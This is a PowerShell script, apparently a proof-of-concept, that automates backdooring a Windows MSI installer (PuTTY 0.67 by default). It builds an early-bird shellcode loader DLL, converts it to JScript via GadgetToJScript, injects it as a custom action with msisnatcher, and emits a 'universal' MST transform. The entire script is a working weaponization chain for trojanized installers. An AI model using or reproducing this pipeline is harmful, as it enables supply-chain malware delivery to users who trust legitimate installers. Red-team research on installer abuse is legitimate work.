param(
    [string]$Shellcode,
    [string]$TargetMsi,
    [ValidateSet("auto","x64","x86")]
    [string]$Arch = "auto"
)

$ErrorActionPreference = "Stop"

# Auto-detect arch from shellcode filename
if ($Arch -eq "auto") {
    if ($Shellcode -and (Split-Path $Shellcode -Leaf) -match '86') { $Arch = "x86" }
    else { $Arch = "x86" }
}
$baseDir = Split-Path -Parent (Split-Path -Parent (Split-Path -Parent $PSScriptRoot))
$pocDir = $PSScriptRoot
$buildDir = Join-Path $pocDir "build"

if (-not (Test-Path $buildDir)) { New-Item -ItemType Directory -Path $buildDir | Out-Null }

if (-not $Shellcode) {
    if ($Arch -eq "x64") { $Shellcode = Join-Path $baseDir "shellcode\calc64.bin" }
    else { $Shellcode = Join-Path $baseDir "shellcode\calc86.bin" }
}

if (-not [System.IO.Path]::IsPathRooted($Shellcode)) {
    $candidates = @((Join-Path $baseDir $Shellcode), (Join-Path $pocDir $Shellcode))
    $resolved = $candidates | Where-Object { Test-Path $_ } | Select-Object -First 1
    if ($resolved) { $Shellcode = $resolved }
}

if (-not (Test-Path $Shellcode)) {
    Write-Error "Shellcode file not found: $Shellcode"
    exit 1
}

if (-not $TargetMsi) {
    $TargetMsi = Join-Path $baseDir "target\putty-0.67-installer.msi"
}

if (-not (Test-Path $TargetMsi)) {
    Write-Error "Target MSI not found: $TargetMsi - Run install.ps1 or target\download.ps1 first to download target MSI installers."
    exit 1
}

$loader    = Join-Path $baseDir "loader\generateLoader.py"
$gadget2js = Join-Path $baseDir "tools\GadgetToJScript\GadgetToJScript.exe"
$snatcher  = Join-Path $baseDir "tools\MSISnatcher\msisnatcher.py"
$torch     = Join-Path $baseDir "tools\wix\torch.exe"
$universal = Join-Path $baseDir "tools\universal-mst\makeItUniversal.py"
$python    = "uv"

$tempDll       = Join-Path $buildDir "gadget_loader.dll"
$tempJsBase    = Join-Path $buildDir "gadget_output"
$payloadJs     = Join-Path $buildDir "payload.js"
$originalMsi   = Join-Path $buildDir "original.msi"
$backdooredMsi = Join-Path $buildDir "backdoored.msi"
$mstOut        = Join-Path $buildDir "transform.mst"

Write-Host "`n[+] Shellcode  : $Shellcode" -ForegroundColor Cyan
Write-Host "[+] Target MSI : $TargetMsi" -ForegroundColor Cyan

# Step 1: Build .NET DLL
Write-Host "`n[+] Step 1: Building .NET DLL with shellcode loader..." -ForegroundColor Green
& $python run --project (Split-Path $loader) $loader $Shellcode -o $tempDll -c $Arch -dv v4 -t earlybird

# Step 2: Convert to JScript via GadgetToJScript
Write-Host "`n[+] Step 2: Converting to JScript via GadgetToJScript..." -ForegroundColor Green
& $gadget2js -a $tempDll -w js -b -o $tempJsBase
$jsFile = "$tempJsBase.js"
if (-not (Test-Path $jsFile)) {
    Write-Error "GadgetToJScript failed."
    exit 1
}

# Step 3: Wrap in function for MSI CustomAction
Write-Host "`n[+] Step 3: Wrapping JScript in RunPayload() function..." -ForegroundColor Green
$jsRaw = Get-Content $jsFile -Raw
$wrappedJs = "function RunPayload() {`r`n$jsRaw`r`n}"
Set-Content -Path $payloadJs -Value $wrappedJs -Encoding ASCII

# Step 4: Copy target MSI
Write-Host "`n[+] Step 4: Copying target MSI..." -ForegroundColor Green
Copy-Item $TargetMsi $originalMsi -Force

# Step 5: Backdoor with msisnatcher script mode
Write-Host "`n[+] Step 5: Backdooring MSI with 'script' attack (JScript)..." -ForegroundColor Green
& $python run --project (Split-Path $snatcher) $snatcher -i $originalMsi script -1 $payloadJs -2 RunPayload $backdooredMsi
if (-not (Test-Path $backdooredMsi)) {
    Write-Error "msisnatcher failed."
    exit 1
}

# Step 6: Generate MST
Write-Host "`n[+] Step 6: Generating MST transform..." -ForegroundColor Green
& $torch $originalMsi $backdooredMsi -out $mstOut
if (-not (Test-Path $mstOut)) {
    Write-Error "torch.exe failed."
    exit 1
}

Remove-Item $tempDll -Force -ErrorAction SilentlyContinue
Remove-Item $jsFile -Force -ErrorAction SilentlyContinue
Remove-Item $payloadJs -Force -ErrorAction SilentlyContinue
Remove-Item $backdooredMsi -Force -ErrorAction SilentlyContinue

# Step 7: Make MST universal
Write-Host "`n[+] Step 7: Patching MST to be universal..." -ForegroundColor Green
& $python run --project (Split-Path $universal) $universal $mstOut $mstOut

Write-Host "`n[+] Done!" -ForegroundColor Green
Write-Host "    Original MSI : $originalMsi" -ForegroundColor Yellow
Write-Host "    Transform    : $mstOut" -ForegroundColor Yellow
